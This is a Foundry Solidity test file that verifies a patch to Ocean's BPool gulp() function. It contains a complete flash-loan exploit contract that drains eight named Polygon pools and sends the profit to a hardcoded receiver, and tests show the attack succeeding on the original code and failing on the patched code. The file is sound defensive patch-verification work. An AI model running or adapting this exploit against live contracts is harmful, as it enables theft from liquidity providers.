// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Ocean BPool / SideStaking drain (Polygon, June 2026).
//
// The fix (patch/fix.diff): BPool.gulp() may only LOWER a token's reserve record to the
// pool's real balance; it no longer raises the record to balanceOf(pool). The mOCEAN the
// pools hold above their records (OPC / publish-market fees, stray transfers) is not LP
// liquidity, so it can no longer be booked into the reserve and redeemed by whoever just
// minted most of the BPT. The patched runtime in patch/runtime/<address>.hex is the patched
// source (patch/src/...) compiled with the on-chain implementation's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode. All 8 pools are EIP-1167 clones that
// delegatecall the implementation, so etching the implementation patches every pool.
//
// Run offline: _shared/run_poc.sh 2026-06-OceanBPoolSideStaking_exp --match-path test/OceanBPoolSideStaking_patch.sol -vv

interface IMOcean {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IFlashPair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function getReserves() external view returns (uint112, uint112, uint32);
    function token0() external view returns (address);
    function token1() external view returns (address);
}

interface IOceanPool {
    function getBaseTokenAddress() external view returns (address);
    function getBalance(address token) external view returns (uint256);
    function joinswapExternAmountIn(uint256 tokenAmountIn, uint256 minPoolAmountOut) external returns (uint256);
    function exitswapPoolAmountIn(uint256 poolAmountIn, uint256 minAmountOut) external returns (uint256);
    function gulp(address token) external;
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}

address constant PROFIT_RECEIVER = 0x3Fa8cF7FeA68C8E76A9838d77889464DdFb6a6cf;
address constant MOCEAN = 0x282d8efCe846A88B159800bd4130ad77443Fa1A1;
address constant FLASH_PAIR = 0xEC554b30Ca0656Ea2404e85528C1d5F885e9E296;
address constant BPOOL_IMPLEMENTATION = 0xBB3051dF2D3E408DAE6E6dAa2296BC6215F0dCFd;

/// The attack from test/OceanBPoolSideStaking_exp.sol (testExploit + uniswapV2Call +
/// drainPool), moved into its own contract so it can run against both versions.
/// cycle() is the same per-pool join -> gulp -> exit with the caller's own mOCEAN.
contract OceanAttacker {
    uint256 private constant FLASH_BORROW_BPS = 9_900;
    uint256 private constant BPS_DENOMINATOR = 10_000;
    uint256 private constant UNISWAP_FEE_NUMERATOR = 1_000;
    uint256 private constant UNISWAP_FEE_DENOMINATOR = 997;
    uint256 private constant MAX_DRAIN_STEPS = 16;

    IMOcean private constant mocean = IMOcean(MOCEAN);
    IFlashPair private constant flashPair = IFlashPair(FLASH_PAIR);

    address[8] public pools = [
        0xe7832A036da14dC3BBcEc5F73a8193221E9F0DA5,
        0x2dd64bA8d9b9B1bB402Aa70214E1Fb1D7AF314a1,
        0x25faf893edCef3b1C94029f01a088448669fcB9a,
        0x1f5927CB77EA8449F0281ed14847A70d7A4f7053,
        0x56A5cf2fB3f5b12e6c4bC4C0f100800D3735E522,
        0x569C692125CF32bAF19E4ce713F9cf43e4c18c2C,
        0x95f57249e6DD394318025068a8BFC841ac6eC0DD,
        0x193F1cE9108644cD4d09C769d8DCD100F2B901D6
    ];

    function run() external {
        uint256 borrowAmount = moceanPairReserve() * FLASH_BORROW_BPS / BPS_DENOMINATOR;
        require(borrowAmount > 0, "empty flash reserve");
        if (flashPair.token0() == MOCEAN) {
            flashPair.swap(borrowAmount, 0, address(this), bytes("mOCEAN flash swap"));
        } else {
            require(flashPair.token1() == MOCEAN, "unexpected pair");
            flashPair.swap(0, borrowAmount, address(this), bytes("mOCEAN flash swap"));
        }
    }

    function uniswapV2Call(address, uint256 amount0, uint256 amount1, bytes calldata) external {
        require(msg.sender == FLASH_PAIR, "only flash pair");
        uint256 borrowed = amount0 > 0 ? amount0 : amount1;
        for (uint256 i; i < pools.length; ++i) {
            drainPool(IOceanPool(pools[i]));
        }
        uint256 repayment = borrowed * UNISWAP_FEE_NUMERATOR / UNISWAP_FEE_DENOMINATOR + 1;
        mocean.transfer(FLASH_PAIR, repayment);
        mocean.transfer(PROFIT_RECEIVER, mocean.balanceOf(address(this)));
    }

    /// One pool's join -> gulp -> exit with this contract's own mOCEAN (no flash loan).
    function cycle(IOceanPool pool) external {
        drainPool(pool);
    }

    function drainPool(IOceanPool pool) private {
        require(pool.getBaseTokenAddress() == MOCEAN, "unexpected base token");
        mocean.approve(address(pool), type(uint256).max);

        uint256 joinSteps;
        while (mocean.balanceOf(address(this)) > 0 && joinSteps < MAX_DRAIN_STEPS) {
            uint256 maxIn = pool.getBalance(MOCEAN) / 2;
            if (maxIn > 0) --maxIn;
            uint256 amountIn = mocean.balanceOf(address(this));
            if (amountIn > maxIn) amountIn = maxIn;
            if (amountIn == 0) break;
            pool.joinswapExternAmountIn(amountIn, 0);
            ++joinSteps;
        }

        pool.gulp(MOCEAN);

        uint256 exitSteps;
        while (pool.balanceOf(address(this)) > 0 && exitSteps < MAX_DRAIN_STEPS) {
            uint256 maxPoolAmountIn = pool.totalSupply() / 4;
            uint256 poolAmountIn = pool.balanceOf(address(this));
            if (poolAmountIn > maxPoolAmountIn) poolAmountIn = maxPoolAmountIn;
            if (poolAmountIn == 0) break;
            pool.exitswapPoolAmountIn(poolAmountIn, 0);
            ++exitSteps;
        }
    }

    function moceanPairReserve() private view returns (uint256 reserve) {
        (uint112 reserve0, uint112 reserve1,) = flashPair.getReserves();
        reserve = flashPair.token0() == MOCEAN ? uint256(reserve0) : uint256(reserve1);
    }
}

contract OceanBPoolSideStakingPatchTest is Test {
    uint256 constant FORK_BLOCK = 89_107_756;
    string constant PATCHED_RUNTIME = "patch/runtime/0xbb3051df2d3e408dae6e6daa2296bc6215f0dcfd.hex";
    IMOcean constant mocean = IMOcean(MOCEAN);
    IOceanPool constant POOL1 = IOceanPool(0xe7832A036da14dC3BBcEc5F73a8193221E9F0DA5);
    // The attacker's flash-borrowed stack in the real run (99% of the pair's mOCEAN).
    uint256 constant STACK = 1_261_592_155_170_953_963_849;

    OceanAttacker attacker;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8549", FORK_BLOCK);
        attacker = new OceanAttacker();
        vm.label(address(attacker), "OceanAttacker");
        vm.label(BPOOL_IMPLEMENTATION, "BPool implementation");
        vm.label(MOCEAN, "mOCEAN");
        vm.label(FLASH_PAIR, "mOCEAN flash pair");
    }

    function _applyPatch() internal {
        vm.etch(BPOOL_IMPLEMENTATION, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _poolsMOcean() internal view returns (uint256 total) {
        for (uint256 i; i < 8; ++i) {
            total += mocean.balanceOf(attacker.pools(i));
        }
    }

    /// Control: on the original BPool the same attack drains the 8 pools.
    function test_vulnerable_exploitDrainsPools() public {
        uint256 poolsBefore = _poolsMOcean();
        uint256 receiverBefore = mocean.balanceOf(PROFIT_RECEIVER);
        attacker.run();
        uint256 profit = mocean.balanceOf(PROFIT_RECEIVER) - receiverBefore;
        emit log_named_decimal_uint("vulnerable: attacker mOCEAN profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: mOCEAN lost by the 8 pools", poolsBefore - _poolsMOcean(), 18);
        assertGt(profit, 120_000 ether, "vulnerable pools should be drained");
    }

    /// The patched BPool: the same attack cannot repay its flash loan and reverts;
    /// the pools and the attacker's receiver are untouched.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolsBefore = _poolsMOcean();
        uint256 receiverBefore = mocean.balanceOf(PROFIT_RECEIVER);
        vm.expectRevert(bytes("ERC20: transfer amount exceeds balance"));
        attacker.run();
        emit log_named_decimal_uint("patched: mOCEAN in the 8 pools before", poolsBefore, 18);
        emit log_named_decimal_uint("patched: mOCEAN in the 8 pools after", _poolsMOcean(), 18);
        assertEq(_poolsMOcean(), poolsBefore, "pools keep their mOCEAN");
        assertEq(mocean.balanceOf(PROFIT_RECEIVER), receiverBefore, "no profit");
    }

    /// The same join -> gulp -> exit over all 8 pools, with the attacker's own 1,261.59 mOCEAN
    /// (no flash loan to repay): on the patched pools it ends with no more than it put in,
    /// and every pool keeps the surplus it holds above its record.
    function test_patched_gulpSurplusNotCapturable() public {
        _applyPatch();
        deal(MOCEAN, address(attacker), STACK);
        uint256 poolsBefore = _poolsMOcean();
        emit log_named_decimal_uint("patched: pool 1 mOCEAN record", POOL1.getBalance(MOCEAN), 18);
        emit log_named_decimal_uint("patched: pool 1 real mOCEAN", mocean.balanceOf(address(POOL1)), 18);
        attacker.cycle(POOL1);
        emit log_named_decimal_uint("patched: attacker mOCEAN after pool 1", mocean.balanceOf(address(attacker)), 18);
        for (uint256 i = 1; i < 8; ++i) {
            attacker.cycle(IOceanPool(attacker.pools(i)));
        }
        uint256 got = mocean.balanceOf(address(attacker));
        emit log_named_decimal_uint("patched: attacker mOCEAN after all 8 pools", got, 18);
        assertLe(got, STACK, "no profit from the cycles");
        assertGe(_poolsMOcean(), poolsBefore, "pools keep their mOCEAN");
    }

    /// Control for the test above: on the original pools the same cycles capture the surplus.
    function test_vulnerable_gulpSurplusCaptured() public {
        deal(MOCEAN, address(attacker), STACK);
        attacker.cycle(POOL1);
        emit log_named_decimal_uint("vulnerable: attacker mOCEAN after pool 1", mocean.balanceOf(address(attacker)), 18);
        for (uint256 i = 1; i < 8; ++i) {
            attacker.cycle(IOceanPool(attacker.pools(i)));
        }
        uint256 got = mocean.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker mOCEAN after all 8 pools", got, 18);
        assertGt(got, STACK + 120_000 ether, "vulnerable cycles capture the surplus");
    }

    /// The patch keeps the pool working: an honest LP joins and exits single-sided at a fair
    /// price, gulp() leaves the record alone while the pool holds a surplus, and still syncs
    /// the record down when the pool really holds less than its record.
    function test_patched_joinExitAndGulpStillWork() public {
        _applyPatch();
        address lp = makeAddr("lp");
        uint256 amountIn = 10 ether;
        deal(MOCEAN, lp, amountIn);

        vm.startPrank(lp);
        mocean.approve(address(POOL1), type(uint256).max);
        uint256 bpt = POOL1.joinswapExternAmountIn(amountIn, 0);
        assertGt(bpt, 0, "join mints BPT");
        assertEq(POOL1.balanceOf(lp), bpt, "LP holds the BPT");
        uint256 out = POOL1.exitswapPoolAmountIn(bpt, 0);
        vm.stopPrank();
        emit log_named_decimal_uint("patched: honest LP joined", amountIn, 18);
        emit log_named_decimal_uint("patched: honest LP exited with", out, 18);
        // join and exit are fee-free and priced on the record: the deposit comes back (wei rounding)
        assertApproxEqAbs(out, amountIn, 1e6, "round trip returns the deposit");

        // Surplus present: gulp() does not credit it.
        uint256 record = POOL1.getBalance(MOCEAN);
        POOL1.gulp(MOCEAN);
        assertEq(POOL1.getBalance(MOCEAN), record, "surplus is not booked into the reserve");

        // Real balance below the record (tokens lost): gulp() syncs the record down.
        deal(MOCEAN, address(POOL1), record / 2);
        POOL1.gulp(MOCEAN);
        assertEq(POOL1.getBalance(MOCEAN), record / 2, "record synced down to the real balance");
    }
}
